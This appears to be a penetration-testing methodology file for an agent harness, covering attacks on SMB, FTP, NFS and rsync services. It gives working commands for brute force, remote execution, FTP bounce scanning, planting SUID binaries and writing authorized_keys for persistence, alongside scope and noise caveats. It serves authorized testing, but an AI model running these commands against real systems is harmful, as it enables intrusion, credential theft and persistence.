
# Internal File Services — Shares, Transfer & Exports

Scope/ROE and severity caveats: see `internal-methodology`. File-specific:
share/FTP brute-forcing, FTP bounce scanning, EternalBlue-class unauthenticated
RCE, and NFS `no_root_squash` writes are loud or crash-prone. SMB in a domain
context (null-session recon, NTLM relay, coercion) also draws on the `ad-*` family.

## SMB

**Null sessions** — anonymous/guest access when not explicitly disabled:

```bash
# UNIX-like
smbclient --no-pass --list //$IP
smbmap -u '' -p '' -H $IP
netexec smb $TARGETS -u '' -p '' --shares
```
```powershell
# Windows — net use with explicit null creds (implicit creds are used otherwise)
net use \\$IP\$SHARE_NAME '' /user:''
```

**Brute force** (noisy, lockout risk — flag before running):

```bash
hydra -L usernames.txt -P passwords.txt $IP -V -f smb
nmap --script smb-brute -p 445 $IP      # guesses logins: check the lockout policy first
```

**Sensitive-data discovery** from an accessible share is metadata-first. The
`spider_plus` module lists readable-file metadata by default; `DOWNLOAD_FLAG=True` is the separate
bulk-download lane and is not part of routine proof. Bound discovery to approved hosts/shares and follow
the minimal-evidence and stop rules in `references/data-impact.md` (invoke from the spine with
`skill_ref('internal-methodology', 'data-impact')`):
```bash
nxc smb $TARGETS -u $USERNAME -p $PASSWORD --shares
# one <host>.json per host in OUTPUT_FOLDER (recon, i.e. /workspace/recon from the pod's workspace):
# the harness keeps each file whole as a `spider-plus-json` artifact and the ledger records what its
# rules select (GPP XML under SYSVOL, unattend files, keys and keepass files, configs, NETLOGON/SYSVOL
# scripts, backups and images, credential-like names), each with a pointer <share>/<path>; the rest
# stays in the artifact, read with artifact_query (kind spider-plus-json)
nxc smb $TARGETS -u $USERNAME -p $PASSWORD -M spider_plus -o OUTPUT_FOLDER=recon
```

Do not replace a bounded proof with recursive `mget *`, a share download, or a database/backup export.

**Authenticated RCE** (needs privileged credentials; noisy — creates
services/files):

| Method | Mechanism | Notes |
|---|---|---|
| PsExec | Uploads payload to `ADMIN$`, Service Control Manager starts it | Well-signatured |
| SmbExec | Creates a service per command, `cmd.exe`/`powershell.exe` directly, no upload | Prefer when AV flags uploaded binaries |
| WmiExec | Executes via WMI | |
| DCOMExec | Executes via DCOM | |
| NetExec | Automates across all the above, falls back between methods | `netexec smb $TARGETS -u $USER -p $PASS -x whoami` |

```bash
# impacket examples — interactive shells; run them in a session
smbexec.py $DOMAIN/$USER:$PASS@$IP
wmiexec.py $DOMAIN/$USER:$PASS@$IP
dcomexec.py $DOMAIN/$USER:$PASS@$IP
```

**Unauthenticated RCE** — SMB protocol-level bugs, version-dependent:

- **EternalBlue** (MS17-010) — SMBv1 crafted-message RCE; also EternalChampion/EternalRomance/EternalSynergy variants.
- **SMBGhost** (CVE-2020-0796) — SMBv3.1.1 compression decompression bug, unauthenticated BSOD/RCE.
- **SMBleed** (CVE-2020-1206) — same decompression path, remote kernel-memory leak; requires SMBv3.1.1 with compression enabled (default).

Confirm patch level before attempting any of these — they're crash-prone
against unpatched-but-fragile targets; treat as exploitative/loud and flag
before running.

## FTP

```bash
# banner grab
telnet -vn $IP $PORT
nc -vn $IP $PORT

# HELP/FEAT for accepted commands and extended features
```

**Anonymous login** (interactive — `ftp` prompts; run it in a session):

```bash
ftp $IP $PORT
# Name: anonymous, Password: (blank or anything)
ftp> ls -a
```

**Brute force**: `msfconsole` (a console — drive it in a session, exec-safe form in `references/exec-safe-tools.md`) →
`auxiliary/scanner/ftp/ftp_login` with `USER_FILE`/`PASS_FILE`.

**FTP sniffing** — unencrypted FTP traffic is plaintext; sniff with
Wireshark from the same broadcast domain or a MITM position (see
`references/recon.md`'s network-positioning section).

**FTP bounce** — abuse the `PORT` command to make the FTP server itself
originate scan traffic or file transfers, hiding the true source:

```bash
nmap --script ftp-bounce -p21 $IP          # check if vulnerable
nmap -v -b -Pn 'user':'pass'@'ftp_server' 'targets_to_scan'  # scan through it
```
Requires: valid creds on the **intermediate** FTP server, and it must accept `PORT` (active-mode) commands. The scanned **target does not need to be FTP at all** — the bounce makes the intermediate originate TCP connections to arbitrary host:port. Write permission is only needed for a bounce-*transfer* (push a file through the relay), not a bounce-*scan*.

## NFS

```bash
showmount -e $TARGET                         # enumerate exported/mountable shares
nxc nfs $TARGET --share /share --ls /        # the pod cannot `mount` (no SYS_ADMIN): browse in userland
nxc nfs $TARGET --share /share --get-file /path/file ./file
```

**`no_root_squash` abuse** — by default remote root is mapped down to
`nfsnobody` on the mounted volume; if `no_root_squash` is set, remote root
keeps root on the share. The privesc lands **server-side**: mount the export
(on a machine where you're root and may mount, never the pod), craft a SUID-root binary
on it — `no_root_squash` preserves root ownership at write time — and the next
time a low-priv user on the NFS **server** (or on any other client mounting
the same export) executes it, they get euid root. Planting it is trivial;
having someone execute it is the operational half (cron jobs, world-readable
paths the server's own users run).

## rsync

Port 873 (rsync daemon). Modules are often exported with no authentication;
read access leaks data, write access is code execution via a planted file.

```bash
nmap -p873 --script rsync-list-modules $TARGET
rsync rsync://$TARGET/                                # list exported modules
rsync -av rsync://$TARGET/<module>/ ./loot/           # pull an anonymous module
```

**Writable module, no auth** — push files back to gain execution/persistence:
drop into a mounted-through path like `authorized_keys`, a cron directory, or a
web root:
```bash
rsync -av ./authorized_keys rsync://$TARGET/<module>/root/.ssh/authorized_keys
```
Authenticated modules (`auth users` / `secrets file`) take a username +
password — brute-forceable, and the daemon's `secrets file` is a looting
target if you land on the host.

## Next steps

Data pulled from a share/export is often credential material feeding
`ad-methodology` (`skill_ref('ad-methodology', 'credential-access')`) or reuse across hosts; a writable share/export/module or
an SMB authenticated-exec win hands off to `skill_ref('windows-host-methodology', 'windows-privesc')`/
`skill_ref('linux-host-methodology', 'linux-privesc')` for local escalation, or `references/pivot-ligolo-chisel.md`
for pivoting. See `internal-methodology` for overall sequencing.
